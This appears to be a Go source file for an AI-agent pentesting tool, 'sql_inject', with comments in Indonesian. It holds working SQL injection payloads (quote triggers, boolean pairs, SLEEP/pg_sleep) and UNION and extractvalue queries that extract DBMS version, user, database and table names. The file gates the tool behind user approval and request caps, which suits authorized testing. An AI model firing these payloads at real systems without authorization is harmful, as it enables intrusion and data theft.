package tools

// sql_inject — konfirmasi SQL injection + ekstraksi metadata bounded (T1).
//
// EKSPLOITASI NATIVE, BUKAN MCP (DESIGN/SECURITY.md §8, DESIGN/TOOLS.md §2):
//   - RiskLevel=high → gate manifest M-A: task diparkir pending_confirmation
//     sampai user menyetujui; model tidak bisa mem-bypass.
//   - Payload DAN query dibangun tool dari korpus tetap. Model hanya memilih
//     target, titik injeksi (nama param), dan subset teknik — tidak ada jalur
//     mengirim query arbitrer (bukan relay sqlmap).
//   - Konfirmasi diferensial: baseline nilai jinak per param + canary acak
//     per run. Tiga teknik: error-based (signature bocor), boolean-based
//     (TRUE ≈ baseline, FALSE beda), time-based (SLEEP/pg_sleep ≥ 2.5 dtk
//     di atas baseline, diverifikasi ulang sekali).
//   - Metadata dibatasi: version, user, database, ≤10 nama tabel — via
//     UNION SELECT (setelah penemuan jumlah kolom 1..8) atau fallback
//     error-based MySQL (extractvalue). Query baca-saja: tanpa DDL/DML,
//     tanpa stacked query destruktif, tanpa file/dump.
//   - Cap request keras per target; berhenti pada param pertama yang
//     terkonfirmasi (bukan enumerasi menyeluruh).

import (
	"context"
	"encoding/hex"
	"errors"
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

// Batas runtime sql_inject — keras, bukan saran.
const (
	// sqlInjectMaxReqPerTarget: biaya SATU pass penuh kasus terburuk (tanpa
	// konfirmasi dini, semua teknik aktif, metadata penuh):
	//
	//	baseline per param   exploitMaxParams x 1                 = 8
	//	error-based          exploitMaxParams x len(payloads)=3   = 24
	//	boolean (2 pair)     exploitMaxParams x 2 x 2             = 32
	//	time-based           sqlTimeMaxAttempts                   = 4
	//	--------------------------------------------------------------
	//	pra-konfirmasi                                            = 68
	//	metadata: discovery  sqlInjectMaxUnionCols x 2 prefix     = 16
	//	metadata: ekstraksi  3 kandidat gagal + kandidat ke-4     = 7
	//	                     (4 query: version+user+db+tables)
	//	--------------------------------------------------------------
	//	total                                                     = 91
	//
	// Cap 96 menyisakan ruang kepala kecil; TestSQLInjectCapCoversFullPass
	// menjaga angka ini tetap sinkron dengan korpus. Cap membatasi TRAFIK,
	// bukan memotong check (pelajaran determinisme web_vuln_probe).
	sqlInjectMaxReqPerTarget = 96
	sqlInjectMaxUnionCols    = 8
	sqlInjectMaxTableNames   = 10
	sqlInjectMaxValueLen     = 160

	// Time-based: SLEEP di payload, ambang delay di atas baseline, dan
	// batas percobaan (tiap percobaan ~sleep detik — dibatasi wall-clock).
	sqlTimeSleepSeconds = 3
	sqlTimeMaxAttempts  = 4
)

// sqlTimeMinDelay ambang delay di atas baseline. 2.5 dtk dari SLEEP(3)
// menyerap jitter; server lambat acak tidak lolos karena pembandingnya
// durasi baseline yang sama-sama diukur run ini.
var sqlTimeMinDelay = 2500 * time.Millisecond

// sqlErrorPayloads: pemicu error sintaks. Semua memakai nilai jinak "1"
// + satu karakter pemicu; tidak ada klausa berbahaya.
var sqlErrorPayloads = []string{
	"1'",  // kutip tunggal (konteks string SQL)
	"1\"", // kutip ganda (konteks numerik/identifier)
	`1\`,  // backslash (MySQL: meng-escape kutip penutup)
}

// sqlBoolPair: pasangan TRUE/FALSE untuk differential boolean-based.
// Dua konteks: string (kutip) dan numerik (tanpa kutip).
type sqlBoolPair struct {
	trueV, falseV, label, style string
}

var sqlBoolPairs = []sqlBoolPair{
	{"1' AND '1'='1", "1' AND '1'='2", "string", "'"},
	{"1 AND 1=1", "1 AND 1=2", "numerik", ""},
}

// sqlTimePayload: payload delay + label DBMS-nya (bila delay terbukti,
// DBMS ikut teridentifikasi).
type sqlTimePayload struct {
	value, label, dbms string
}

func sqlTimePayloads() []sqlTimePayload {
	return []sqlTimePayload{
		{fmt.Sprintf("1' AND SLEEP(%d)-- -", sqlTimeSleepSeconds), "SLEEP", "mysql"},
		{fmt.Sprintf("1' AND (SELECT 1 FROM pg_sleep(%d))-- -", sqlTimeSleepSeconds), "pg_sleep", "postgres"},
	}
}

// SQLInject membuat tool `sql_inject`.
func SQLInject() *registry.Tool {
	return &registry.Tool{
		Name:     "sql_inject",
		Version:  "1.0.0",
		Category: "web",
		Kind:     registry.KindScanner,
		// O-2: high → gateway memarkir task untuk persetujuan user. Ini
		// eksploitasi nyata (bounded) — bukan lagi deteksi pasif.
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "metadata"},
		MaxTargets:  exploitMaxTargets,
		Description: "Confirm SQL injection on user-approved URLs with a fixed, tool-built payload corpus (error-based, boolean-based differential, time-based SLEEP/pg_sleep), then extract bounded metadata (DBMS version, current user, database, up to 10 table names) via tool-built read-only UNION/error-based queries. No arbitrary query relay, no writes, no dumps; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s), http(s)://host/path?param=value (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated injection points (query parameter names) to focus on; names not present in the URL are added as new query params. Default: every query param in the URL (max 8)"},
			{Name: "techniques", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset: error,boolean,time. Default: all three"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds; raised to 6500 when the time-based technique is enabled"},
		},
		Run: runSQLInject,
	}
}

// sqlInjectionPoint: titik injeksi yang terkonfirmasi.
type sqlInjectionPoint struct {
	param     string
	style     string // "'", "\"", atau "" (numerik) — urutan prefix UNION
	dbms      string
	technique string
}

// sqlBaseline: respons nilai jinak untuk satu param (pembanding diferensial).
type sqlBaseline struct {
	status int
	length int
	sig    bool
	dur    time.Duration
}

// sqlInjectResult satu baris artifact sql_inject.jsonl.
type sqlInjectResult struct {
	Target    string   `json:"target"`
	Param     string   `json:"param,omitempty"`
	Technique string   `json:"technique,omitempty"`
	DBMS      string   `json:"dbms,omitempty"`
	Evidence  string   `json:"evidence,omitempty"`
	Version   string   `json:"version,omitempty"`
	User      string   `json:"user,omitempty"`
	Database  string   `json:"database,omitempty"`
	Tables    []string `json:"tables,omitempty"`
	Requests  int      `json:"requests"`
	Note      string   `json:"note,omitempty"`
}

type sqlInjectOutcome struct {
	result   sqlInjectResult
	rows     []registry.Row
	counters map[string]int64
}

func runSQLInject(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	want, err := exploitSubset(strParam(in.Params, "techniques", ""), []string{"error", "boolean", "time"})
	if err != nil {
		return registry.Output{}, err
	}
	focus := exploitFocusParams(strParam(in.Params, "params", ""))

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	if want["time"] && timeoutMs < 6500 {
		ev.Log("info", fmt.Sprintf("timeout_ms %d dinaikkan ke 6500 supaya teknik time-based (SLEEP %d dtk) muat", timeoutMs, sqlTimeSleepSeconds))
		timeoutMs = 6500
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []sqlInjectResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := sqlInjectOne(ctx, client, target, focus, want)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Technique != "" && len(samples) < 20 {
			s := fmt.Sprintf("confirmed sqli @ %s (param=%s teknik=%s dbms=%s)",
				oc.result.Target, oc.result.Param, oc.result.Technique, oc.result.DBMS)
			samples = append(samples, s)
		}
		if len(oc.result.Tables) > 0 || oc.result.Version != "" {
			if len(samples) < 20 {
				samples = append(samples, fmt.Sprintf("metadata @ %s %s version=%s user=%s db=%s tables=%s",
					oc.result.Target, oc.result.DBMS, oc.result.Version, oc.result.User,
					oc.result.Database, strings.Join(oc.result.Tables, ",")))
			}
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada injeksi SQL yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: korpus payload + query dibangun tool (error/boolean/time, UNION/extractvalue baca-saja) — tidak ada relay query dari model, tanpa tulis/DDL/stacked destruktif",
		fmt.Sprintf("cap keras %d request/target, %d target", sqlInjectMaxReqPerTarget, exploitMaxTargets),
		"konfirmasi diferensial: baseline nilai jinak per param + token acak per run; berhenti pada param pertama yang terkonfirmasi (bukan enumerasi menyeluruh)",
		fmt.Sprintf("metadata dibatasi: version/user/database + maks %d nama tabel; nilai dipotong %d karakter", sqlInjectMaxTableNames, sqlInjectMaxValueLen),
	}
	if want["time"] {
		notes = append(notes, fmt.Sprintf("time-based memakai SLEEP(%d) dan diverifikasi ulang sekali (ambang %.1f dtk di atas baseline)", sqlTimeSleepSeconds, sqlTimeMinDelay.Seconds()))
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "sql_inject.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis sql_inject.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "sql_inject.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "sql_inject", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// sqlInjectOne memproses satu target: baseline → error → boolean → time →
// metadata. Deterministik: urutan param terurut, urutan teknik tetap.
func sqlInjectOne(ctx context.Context, c *vulnClient, target string, focus []string, want map[string]bool) sqlInjectOutcome {
	oc := sqlInjectOutcome{counters: map[string]int64{}}
	oc.result = sqlInjectResult{Target: target}
	used := 0
	finish := func() sqlInjectOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) sqlInjectOutcome {
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}

	params := exploitParamNames(target)
	if len(focus) > 0 {
		params = focus
	}
	if len(params) == 0 {
		oc.counters["skipped_no_params"]++
		oc.result.Note = "tidak ada query param di URL — sebutkan `params` untuk menargetkan nama param"
		return finish()
	}

	// Baseline per param: nilai jinak "1" — pembanding yang adil untuk
	// semua teknik (URL chained membawa payload lama di param lain; hanya
	// param yang diprobe yang berbeda antara baseline dan payload).
	baselines := map[string]sqlBaseline{}
	exhausted := false
	failed := 0
	for _, p := range params {
		u := injectParam(target, p, "1")
		status, _, body, dur, err := exploitFetchTimed(ctx, c, u, &used, sqlInjectMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			exhausted = true
			break
		}
		if err != nil {
			failed++
			continue
		}
		baselines[p] = sqlBaseline{status: status, length: len(body), sig: bodyHasSQLSig(body), dur: dur}
	}
	if len(baselines) == 0 {
		return fail("baseline tidak dapat diambil untuk semua param (target mati/timeout?)")
	}
	if failed > 0 {
		evNote := fmt.Sprintf("%d dari %d baseline gagal diambil — param itu dilewati", failed, len(params))
		oc.counters["baseline_errors"] += int64(failed)
		if oc.result.Note == "" {
			oc.result.Note = evNote
		}
	}

	confirmed := false
	var point sqlInjectionPoint
	var evidence, confirmURL string
	if !exhausted {
		for _, technique := range []string{"error", "boolean", "time"} {
			if !want[technique] || exhausted {
				continue
			}
			var found bool
			switch technique {
			case "error":
				point, evidence, confirmURL, found, exhausted = sqlTryError(ctx, c, target, params, baselines, &used)
			case "boolean":
				point, evidence, confirmURL, found, exhausted = sqlTryBoolean(ctx, c, target, params, baselines, &used)
			case "time":
				point, evidence, confirmURL, found, exhausted = sqlTryTime(ctx, c, target, params, baselines, &used)
			}
			if found {
				point.technique = technique
				confirmed = true
				break
			}
		}
	}

	if confirmed {
		oc.result.Param = point.param
		oc.result.Technique = point.technique
		oc.result.DBMS = point.dbms
		oc.result.Evidence = evidence
		oc.counters["confirmed"]++
		oc.counters["confirmed_"+point.technique]++
		oc.rows = append(oc.rows, registry.Row{
			Target: confirmURL, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("SQL injection (%s-based) di param %q (dbms=%s) — %s", point.technique, point.param, dbmsOrUnknown(point.dbms), evidence)),
			Extra:  extraJSON(map[string]any{"param": point.param, "technique": point.technique, "dbms": point.dbms}),
		})

		// Metadata (bounded) — hanya setelah konfirmasi, sisa anggaran.
		meta, note, metaExhausted := sqlExtractMetadata(ctx, c, target, point, &used)
		if note != "" {
			oc.result.Note = note
		}
		if metaExhausted {
			exhausted = true
		}
		if len(meta) > 0 {
			oc.result.Version = meta["version"]
			oc.result.User = meta["user"]
			oc.result.Database = meta["database"]
			if t := meta["tables"]; t != "" {
				oc.result.Tables = splitTableNames(t)
			}
			oc.counters["metadata"]++
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "metadata",
				Detail: sanitizeDetail(sqlMetadataDetail(point.dbms, oc.result)),
				Extra:  marshalAny(sqlMetadataExtraOf(point.dbms, oc.result)),
			})
		}
	}
	return finish()
}

// sqlTryError: kutip/backslash → signature error SQL muncul di body
// sedangkan baseline (nilai jinak) tidak memuatnya. Kandidat pertama
// menghentikan korpus (hemat request; injeksi sudah terbukti).
func sqlTryError(ctx context.Context, c *vulnClient, target string, params []string, baselines map[string]sqlBaseline, used *int) (sqlInjectionPoint, string, string, bool, bool) {
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		for _, payload := range sqlErrorPayloads {
			u := injectParam(target, p, payload)
			_, _, body, err := exploitFetch(ctx, c, u, used, sqlInjectMaxReqPerTarget)
			if errors.Is(err, errExploitBudget) {
				return sqlInjectionPoint{}, "", "", false, true
			}
			if err != nil {
				continue
			}
			sig, hit := sqlSigMatch(body)
			if !hit || bl.sig {
				continue
			}
			ev := "signature error SQL muncul: \"" + sig + "\""
			return sqlInjectionPoint{param: p, style: quoteStyleOf(payload), dbms: fingerprintSQLSig(body)}, ev, u, true, false
		}
	}
	return sqlInjectionPoint{}, "", "", false, false
}

// sqlTryBoolean: differential — TRUE ≈ baseline DAN FALSE beda dari TRUE
// (status berbeda atau panjang di luar toleransi). Refleksi input tidak
// lolos: TRUE dan FALSE sama-sama ter-refleksi dengan panjang sama.
func sqlTryBoolean(ctx context.Context, c *vulnClient, target string, params []string, baselines map[string]sqlBaseline, used *int) (sqlInjectionPoint, string, string, bool, bool) {
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		for _, pair := range sqlBoolPairs {
			uT := injectParam(target, p, pair.trueV)
			statusT, _, bodyT, errT := exploitFetch(ctx, c, uT, used, sqlInjectMaxReqPerTarget)
			if errors.Is(errT, errExploitBudget) {
				return sqlInjectionPoint{}, "", "", false, true
			}
			if errT != nil {
				continue
			}
			uF := injectParam(target, p, pair.falseV)
			statusF, _, bodyF, errF := exploitFetch(ctx, c, uF, used, sqlInjectMaxReqPerTarget)
			if errors.Is(errF, errExploitBudget) {
				return sqlInjectionPoint{}, "", "", false, true
			}
			if errF != nil {
				continue
			}
			trueSimilar := statusT == bl.status && exploitSimilarLen(len(bodyT), bl.length)
			falseDiffersT := statusF != statusT || !exploitSimilarLen(len(bodyF), len(bodyT))
			falseDiffersBase := statusF != bl.status || !exploitSimilarLen(len(bodyF), bl.length)
			if trueSimilar && falseDiffersT && falseDiffersBase {
				ev := fmt.Sprintf("differential %s: TRUE ≈ baseline (%d byte), FALSE beda (%d byte/status %d)", pair.label, len(bodyT), len(bodyF), statusF)
				return sqlInjectionPoint{param: p, style: pair.style}, ev, uF, true, false
			}
		}
	}
	return sqlInjectionPoint{}, "", "", false, false
}

// sqlTryTime: delay ≥ sqlTimeMinDelay di atas baseline, diverifikasi ulang
// sekali dengan payload yang sama (anti-FP server lambat acak).
func sqlTryTime(ctx context.Context, c *vulnClient, target string, params []string, baselines map[string]sqlBaseline, used *int) (sqlInjectionPoint, string, string, bool, bool) {
	attempts := 0
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		for _, tp := range sqlTimePayloads() {
			if attempts >= sqlTimeMaxAttempts {
				return sqlInjectionPoint{}, "", "", false, false
			}
			attempts++
			u := injectParam(target, p, tp.value)
			_, _, _, dur, err := exploitFetchTimed(ctx, c, u, used, sqlInjectMaxReqPerTarget)
			if errors.Is(err, errExploitBudget) {
				return sqlInjectionPoint{}, "", "", false, true
			}
			if err != nil || dur < bl.dur+sqlTimeMinDelay {
				continue
			}
			// Kandidat — verifikasi ulang sekali (hitungan percobaan tetap
			// dibatasi cap).
			if attempts >= sqlTimeMaxAttempts {
				continue
			}
			attempts++
			_, _, _, dur2, err2 := exploitFetchTimed(ctx, c, u, used, sqlInjectMaxReqPerTarget)
			if errors.Is(err2, errExploitBudget) {
				return sqlInjectionPoint{}, "", "", false, true
			}
			if err2 != nil || dur2 < bl.dur+sqlTimeMinDelay {
				continue
			}
			ev := fmt.Sprintf("delay %.1f dtk vs baseline %.0f ms (%s) — terverifikasi ulang", dur2.Seconds(), float64(bl.dur.Milliseconds()), tp.label)
			return sqlInjectionPoint{param: p, style: "'", dbms: tp.dbms}, ev, u, true, false
		}
	}
	return sqlInjectionPoint{}, "", "", false, false
}

// sqlMetadataQueries: query baca-saja tetap per DBMS. Semua dibangun tool;
// model tidak pernah menyentuh isinya.
type sqlMetaQuery struct{ key, expr string }

func sqlMetadataQueries(dbms string) []sqlMetaQuery {
	switch dbms {
	case "mysql":
		return []sqlMetaQuery{
			{"version", "@@version"},
			{"user", "current_user()"},
			{"database", "database()"},
			{"tables", "SELECT GROUP_CONCAT(table_name SEPARATOR '|') FROM information_schema.tables WHERE table_schema=database()"},
		}
	case "postgres":
		return []sqlMetaQuery{
			{"version", "version()"},
			{"user", "current_user"},
			{"database", "current_database()"},
			{"tables", "SELECT string_agg(table_name,'|') FROM (SELECT table_name FROM information_schema.tables LIMIT 10) t"},
		}
	case "mssql":
		return []sqlMetaQuery{
			{"version", "@@version"},
			{"user", "SUSER_SNAME()"},
			{"database", "DB_NAME()"},
			{"tables", "SELECT STRING_AGG(name,'|') FROM (SELECT TOP 10 name FROM sys.tables) t"},
		}
	case "sqlite":
		return []sqlMetaQuery{
			{"version", "sqlite_version()"},
			{"tables", "SELECT group_concat(name,'|') FROM (SELECT name FROM sqlite_master WHERE type='table' LIMIT 10)"},
		}
	}
	return nil
}

// sqlDBMSCandidates: urutan kandidat syntax ekstraksi. DBMS yang sudah
// terfingerprint → satu kandidat; belum → coba empat syntax umum pada
// query pertama, lalu kunci yang berhasil (bounded).
func sqlDBMSCandidates(dbms string) []string {
	if dbms != "" {
		if dbms == "oracle" {
			return nil // teridentifikasi tapi belum didukung
		}
		return []string{dbms}
	}
	return []string{"mysql", "postgres", "mssql", "sqlite"}
}

// sqlConcatWrap membungkus ekspresi dengan marker (teks acak per run)
// supaya nilainya bisa diekstrak dari body: marker + nilai + marker.
func sqlConcatWrap(dbms, marker, expr string) string {
	switch dbms {
	case "mysql":
		hexMarker := "0x" + hex.EncodeToString([]byte(marker))
		return "CONCAT(" + hexMarker + ",(" + expr + ")," + hexMarker + ")"
	case "mssql":
		return "'" + marker + "'+CAST((" + expr + ") AS NVARCHAR(MAX))+'" + marker + "'"
	default: // postgres, sqlite
		return "'" + marker + "'||(" + expr + ")||'" + marker + "'"
	}
}

// sqlUnionPrefixes: urutan prefix UNION — style konfirmasi dulu, lalu
// alternatif (string vs numerik), keduanya bounded. Style `\` (backslash
// MySQL) tetap konteks string, jadi prefix-nya sama dengan `'`.
func sqlUnionPrefixes(style string) []string {
	if style == `"` {
		return []string{`1" `, "1 "}
	}
	return []string{"1' ", "1 "}
}

// sqlExtractMetadata: penemuan kolom UNION (1..8) + ekstraksi query tetap.
// Return: nilai (map key→value), catatan, budget-habis.
func sqlExtractMetadata(ctx context.Context, c *vulnClient, target string, point sqlInjectionPoint, used *int) (map[string]string, string, bool) {
	if point.dbms == "oracle" {
		return nil, "metadata dilewati: DBMS Oracle teridentifikasi tapi belum didukung (query tetap dibangun tool)", false
	}
	token := exploitToken()
	marker := "~~" + token + "~~"

	// Penemuan jumlah kolom: literal marker di kolom pertama; jumlah
	// kolom cocok → marker muncul, mismatch → error kolom (tanpa marker).
	// GERBANG ANTI-ECHO: halaman error/debug yang meng-echo payload juga
	// memuat marker — itu BUKAN bukti evaluasi. Respons yang memuat teks
	// query kita sendiri ("UNION SELECT") ditolak; bug nyata yang
	// ditangkap test: echo error pernah mengunci jumlah kolom yang salah
	// dan mengekstrak ekspresi mentah sebagai "nilai".
	prefix, cols := "", 0
	for _, pf := range sqlUnionPrefixes(point.style) {
		for n := 1; n <= sqlInjectMaxUnionCols; n++ {
			list := "'" + marker + "'" + strings.Repeat(",NULL", n-1)
			u := injectParam(target, point.param, pf+"UNION SELECT "+list+" -- -")
			_, _, body, err := exploitFetch(ctx, c, u, used, sqlInjectMaxReqPerTarget)
			if errors.Is(err, errExploitBudget) {
				return nil, "ekstraksi metadata terpotong: anggaran request habis", true
			}
			if err != nil {
				continue
			}
			if strings.Contains(body, marker) && !sqlBodyEchoesQuery(body) {
				prefix, cols = pf, n
				break
			}
		}
		if cols > 0 {
			break
		}
	}

	if cols == 0 {
		// Fallback error-based MySQL (extractvalue) — hanya bila DBMS
		// sudah terfingerprint mysql.
		if point.dbms == "mysql" {
			vals, note, ex := sqlExtractViaError(ctx, c, target, point, marker, used)
			return vals, note, ex
		}
		return nil, "ekstraksi metadata dilewati: jumlah kolom UNION (1.." + fmt.Sprint(sqlInjectMaxUnionCols) + ") tidak terdeteksi", false
	}

	// Ekstraksi: coba kandidat syntax DBMS pada query pertama; yang
	// berhasil dikunci untuk query sisanya.
	vals := map[string]string{}
	for _, cand := range sqlDBMSCandidates(point.dbms) {
		qs := sqlMetadataQueries(cand)
		if len(qs) == 0 {
			continue
		}
		v, ok, ex := sqlUnionExtractOne(ctx, c, target, point.param, prefix, cols, marker, cand, qs[0].expr, used)
		if ex {
			return vals, "ekstraksi metadata terpotong: anggaran request habis", true
		}
		if !ok {
			continue
		}
		vals[qs[0].key] = v
		for _, q := range qs[1:] {
			v2, ok2, ex2 := sqlUnionExtractOne(ctx, c, target, point.param, prefix, cols, marker, cand, q.expr, used)
			if ex2 {
				return vals, "ekstraksi metadata terpotong: anggaran request habis", true
			}
			if ok2 {
				vals[q.key] = v2
			}
		}
		return vals, "", false
	}
	return nil, "ekstraksi metadata dilewati: syntax DBMS tidak dikenal (mysql/postgres/mssql/sqlite dicoba)", false
}

// sqlUnionExtractOne: satu query UNION — marker+nilai+marker di kolom
// pertama, NULL di sisanya. Gerbang anti-echo: respons yang merefleksikan
// query kita (memuat "UNION SELECT" / marker muncul >2 kali karena echo)
// bukan hasil evaluasi.
func sqlUnionExtractOne(ctx context.Context, c *vulnClient, target, param, prefix string, cols int, marker, dbms, expr string, used *int) (string, bool, bool) {
	list := sqlConcatWrap(dbms, marker, expr) + strings.Repeat(",NULL", cols-1)
	u := injectParam(target, param, prefix+"UNION SELECT "+list+" -- -")
	_, _, body, err := exploitFetch(ctx, c, u, used, sqlInjectMaxReqPerTarget)
	if errors.Is(err, errExploitBudget) {
		return "", false, true
	}
	if err != nil {
		return "", false, false
	}
	if sqlBodyEchoesQuery(body) {
		return "", false, false
	}
	v, ok := markerExtract(body, marker, marker, sqlInjectMaxValueLen)
	if !ok {
		return "", false, false
	}
	return exploitPrintable(v, sqlInjectMaxValueLen), true, false
}

// sqlBodyEchoesQuery: respons memuat teks query yang kita kirim — halaman
// error/debug yang meng-echo payload. Marker di respons seperti itu tidak
// membuktikan apa pun; ekstraksi harus dilewati, bukan salah lapor.
// (Server yang mengevaluasi TAPI juga meng-echo query = false negative
// yang diterima: FP lebih mahal daripada FN.)
func sqlBodyEchoesQuery(body string) bool {
	return strings.Contains(body, "UNION SELECT") || strings.Contains(body, "union select")
}

// sqlExtractViaError: fallback MySQL extractvalue — nilainya muncul di
// pesan error (dipotong server ~32 karakter; dicatat di catatan).
func sqlExtractViaError(ctx context.Context, c *vulnClient, target string, point sqlInjectionPoint, marker string, used *int) (map[string]string, string, bool) {
	qs := sqlMetadataQueries("mysql")
	if len(qs) == 0 {
		return nil, "", false
	}
	hexMarker := "0x" + hex.EncodeToString([]byte(marker))
	vals := map[string]string{}
	for _, q := range qs {
		u := injectParam(target, point.param, "1' AND extractvalue(1,CONCAT("+hexMarker+",("+q.expr+")))-- -")
		_, _, body, err := exploitFetch(ctx, c, u, used, sqlInjectMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			return vals, "ekstraksi metadata terpotong: anggaran request habis", true
		}
		if err != nil {
			continue
		}
		// Pesan: XPATH syntax error: '<marker><nilai…>'
		if v, ok := markerExtract(body, marker, "'", sqlInjectMaxValueLen); ok {
			vals[q.key] = exploitPrintable(v, sqlInjectMaxValueLen)
		}
	}
	if len(vals) == 0 {
		return nil, "ekstraksi metadata dilewati: UNION dan extractvalue tidak menghasilkan nilai", false
	}
	return vals, "nilai via extractvalue dipotong server (~32 karakter)", false
}

// splitTableNames: pisah daftar tabel hasil agregasi ('|') — bounded.
func splitTableNames(raw string) []string {
	var out []string
	for _, part := range strings.Split(raw, "|") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		out = append(out, part)
		if len(out) >= sqlInjectMaxTableNames {
			break
		}
	}
	return out
}

type sqlMetadataExtra struct {
	DBMS     string   `json:"dbms,omitempty"`
	Version  string   `json:"version,omitempty"`
	User     string   `json:"user,omitempty"`
	Database string   `json:"database,omitempty"`
	Tables   []string `json:"tables,omitempty"`
}

func sqlMetadataExtraOf(dbms string, r sqlInjectResult) sqlMetadataExtra {
	return sqlMetadataExtra{DBMS: dbms, Version: r.Version, User: r.User, Database: r.Database, Tables: r.Tables}
}

func sqlMetadataDetail(dbms string, r sqlInjectResult) string {
	var b strings.Builder
	b.WriteString(dbmsOrUnknown(dbms))
	if r.Version != "" {
		b.WriteString(" version=" + r.Version)
	}
	if r.User != "" {
		b.WriteString(" user=" + r.User)
	}
	if r.Database != "" {
		b.WriteString(" db=" + r.Database)
	}
	if len(r.Tables) > 0 {
		fmt.Fprintf(&b, " tables=%s (%d)", strings.Join(r.Tables, ","), len(r.Tables))
	}
	return b.String()
}

// sqlSigMatch: signature error SQL pertama yang cocok di body.
func sqlSigMatch(body string) (string, bool) {
	low := strings.ToLower(body)
	for _, sig := range sqlErrorSignatures {
		if strings.Contains(low, sig) {
			return sig, true
		}
	}
	return "", false
}

// fingerprintSQLSig: tebakan DBMS dari teks error yang bocor.
func fingerprintSQLSig(body string) string {
	low := strings.ToLower(body)
	switch {
	case strings.Contains(low, "mysql"), strings.Contains(low, "mariadb"), strings.Contains(low, "mysqli"), strings.Contains(low, "mysql_"):
		return "mysql"
	case strings.Contains(low, "postgres"), strings.Contains(low, "pg_query"), strings.Contains(low, "psql"):
		return "postgres"
	case strings.Contains(low, "mssql"), strings.Contains(low, "sql server"), strings.Contains(low, "sqlserver"), strings.Contains(low, "microsoft ole db"), strings.Contains(low, "odbc sql server"), strings.Contains(low, "unclosed quotation mark"):
		return "mssql"
	case strings.Contains(low, "sqlite"):
		return "sqlite"
	case strings.Contains(low, "ora-"):
		return "oracle"
	}
	return ""
}

// quoteStyleOf: karakter pemicu terakhir payload error.
func quoteStyleOf(payload string) string {
	switch {
	case strings.HasSuffix(payload, `\`):
		return `\`
	case strings.HasSuffix(payload, `"`):
		return `"`
	default:
		return "'"
	}
}

func dbmsOrUnknown(dbms string) string {
	if dbms == "" {
		return "unknown"
	}
	return dbms
}
